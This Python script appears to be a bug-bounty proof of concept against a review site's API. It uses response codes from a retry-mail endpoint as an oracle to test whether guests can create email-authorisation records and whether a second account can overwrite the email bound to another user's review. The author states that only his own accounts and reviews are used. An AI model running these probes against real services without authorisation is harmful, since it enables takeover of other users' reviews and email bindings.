#!/usr/bin/env python3
# step16c_overwrite.py — Шаг 16.5: два решающих теста привязки почты к отзыву.
#
# ИЗМЕРИМЫЙ ПРИЗНАК (без чтения почты), установлен шагом 16.4:
#   retry-mail?id=<X>&email=<E> отвечает
#     404 «Пользователь не был найден по данным авторизации» — записи (X, E) НЕТ
#     200 «Письмо с токеном отправлено»                        — запись (X, E) ЕСТЬ
#   => наличие записи авторизации читается по коду ответа. Это оракул состояния.
#
# ТЕСТ 1 (T1): создаёт ли add-mail-auth запись БЕЗ JWT (гость)?
#   T1a retry(id, E1) без записи         -> ожидаем 404
#   T1b add-mail-auth(id, E1) БЕЗ JWT    -> 200?
#   T1c retry(id, E1) с JWT              -> 200 = запись создана гостем (неаутентифицированная запись)
#
# ТЕСТ 2 (T2): перезаписывает ли ДРУГОЙ аккаунт привязку на МОЁМ отзыве?
#   T2a ACC1 add-mail-auth(id, E1)       -> привязка к E1
#   T2b ACC1 retry(id, E1)               -> 200 (контроль: привязка E1 есть)
#   T2c ACC2 add-mail-auth(id, E2)       -> ЧУЖОЙ аккаунт на МОЁМ отзыве
#   T2d ACC1 retry(id, E1)               -> 404 = привязка E1 СНЕСЕНА чужим запросом (перезапись)
#   T2e ACC1 retry(id, E2)               -> 200 = теперь привязан адрес, заданный ACC2
#
# Все отзывы и оба адреса — мои. Писем на чужие адреса нет. Ничего не удаляю.
#
# Usage: python3 _tools/step16c_overwrite.py

import os
import time

import requests

API = os.environ.get("API_BASE", "https://myreviews.dev/v1")
BB = os.environ.get("BB_HEADER", "X-Bug-Bounty: Al_x_Pv")
OUT = "_session/_tmp/step16c_overwrite.txt"
PAUSE = 2.5

R_T1 = 13388018   # свой отзыв ACC1, по которому привязок не делали
R_T2 = 13388128   # свой отзыв ACC1, по которому привязок не делали

_l = None


def log(*a):
    s = " ".join(str(x) for x in a) if a else ""
    print(s)
    if _l:
        _l.write(s + "\n")
        _l.flush()


def load_env(path=".env"):
    for raw in open(path, encoding="utf-8"):
        s = raw.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        if not k.replace("_", "").isalnum():
            continue
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
            v = v[1:-1]
        os.environ.setdefault(k, v)


def mask(m):
    if not m or "@" not in m:
        return "***"
    a, b = m.split("@", 1)
    return f"{a[:2]}***@{b}"


S = requests.Session()
S.headers.update({"X-Bug-Bounty": BB, "Accept": "application/json"})


def get(path, token=None):
    h = {"Authorization": f"Bearer {token}"} if token else {}
    r = S.get(f"{API}/{path}", headers=h, timeout=40)
    time.sleep(PAUSE)
    return r


def brief(r):
    try:
        j = r.json()
        if isinstance(j, dict):
            return f"{r.status_code} message={str(j.get('message'))[:90]!r}"
    except Exception:
        pass
    return f"{r.status_code} {r.text[:120]!r}"


def main():
    global _l
    os.makedirs("_session/_tmp", exist_ok=True)
    _l = open(OUT, "w", encoding="utf-8")
    load_env()
    T1 = os.environ["MR_ACC1_JWT"]
    T2 = os.environ["MR_ACC2_JWT"]
    E1 = os.environ["MR_ACC1_EMAIL"]
    E2 = os.environ["MR_ACC2_EMAIL"]

    log("=== STEP16.5: неаутентифицированная запись + перезапись привязки почты ===")
    log("время:", time.strftime("%Y-%m-%dT%H:%M:%S%z"))
    log(f"E1(ACC1)={mask(E1)}  E2(ACC2)={mask(E2)}")
    log(f"отзыв T1={R_T1}, отзыв T2={R_T2} (оба — мои, на моей фирме 96978)")
    log("")
    log("ОРАКУЛ: retry-mail 404 = записи (отзыв, почта) нет; 200 = запись есть")
    log("")

    res = {}

    # ------------------------------------------------------------------ T1
    log("### T1. Создаёт ли запись гость (без JWT)?")
    log(f"T1a. retry-mail({R_T1}, E1) ДО — ожидаем 404 (записи нет)")
    r = get(f"review/retry-mail?id={R_T1}&email={E1}", T1)
    res["T1a retry до"] = r.status_code
    log("   ->", brief(r))

    log(f"T1b. add-mail-auth({R_T1}, E1) БЕЗ JWT — гость")
    r = get(f"review/add-mail-auth?id={R_T1}&email={E1}&name=Mr16guest")
    res["T1b add-mail-auth без JWT"] = r.status_code
    log("   ->", brief(r))

    log(f"T1c. retry-mail({R_T1}, E1) ПОСЛЕ гостевого вызова — 200 => запись создана гостем")
    r = get(f"review/retry-mail?id={R_T1}&email={E1}", T1)
    res["T1c retry после"] = r.status_code
    log("   ->", brief(r))
    t1_created = (res["T1a retry до"] == 404 and res["T1c retry после"] == 200)

    # ------------------------------------------------------------------ T2
    log("")
    log("### T2. Перезаписывает ли ЧУЖОЙ аккаунт привязку на МОЁМ отзыве?")
    log(f"T2a. ACC1 add-mail-auth({R_T2}, E1) — привязка к моей почте")
    r = get(f"review/add-mail-auth?id={R_T2}&email={E1}&name=Mr16own", T1)
    res["T2a ACC1 add-mail-auth E1"] = r.status_code
    log("   ->", brief(r))

    log(f"T2b. ACC1 retry-mail({R_T2}, E1) — контроль: привязка E1 есть")
    r = get(f"review/retry-mail?id={R_T2}&email={E1}", T1)
    res["T2b retry E1"] = r.status_code
    log("   ->", brief(r))

    log(f"T2c. ACC2 add-mail-auth({R_T2}, E2) — ЧУЖОЙ аккаунт на моём отзыве")
    r = get(f"review/add-mail-auth?id={R_T2}&email={E2}&name=Mr16other", T2)
    res["T2c ACC2 add-mail-auth E2"] = r.status_code
    log("   ->", brief(r))

    log(f"T2d. ACC1 retry-mail({R_T2}, E1) — 404 => моя привязка снесена чужим запросом")
    r = get(f"review/retry-mail?id={R_T2}&email={E1}", T1)
    res["T2d retry E1 после"] = r.status_code
    log("   ->", brief(r))

    log(f"T2e. ACC1 retry-mail({R_T2}, E2) — 200 => теперь привязан адрес, заданный ACC2")
    r = get(f"review/retry-mail?id={R_T2}&email={E2}", T1)
    res["T2e retry E2"] = r.status_code
    log("   ->", brief(r))

    log("")
    log("### T3. confirm-mail на моём отзыве с адресом, заданным ACC2, и неверным кодом")
    log("     (403 «неверный токен» = проверка дошла до валидации кода)")
    r = get(f"review/confirm-mail?id={R_T2}&email={E2}&token=0000", T1)
    res["T3 confirm E2 0000"] = r.status_code
    log("   ->", brief(r))

    log("")
    log("### ИТОГ")
    for k, v in res.items():
        log(f"  {k:30s} {v}")
    log("")
    log(f"  T1 (гость создаёт запись): {'ДА' if t1_created else 'НЕТ'}")
    log(f"  T2 (чужой аккаунт перезаписал привязку): "
        f"{'ДА' if (res['T2b retry E1'] == 200 and res['T2d retry E1 после'] == 404 and res['T2e retry E2'] == 200) else 'НЕТ'}")
    _l.close()


if __name__ == "__main__":
    main()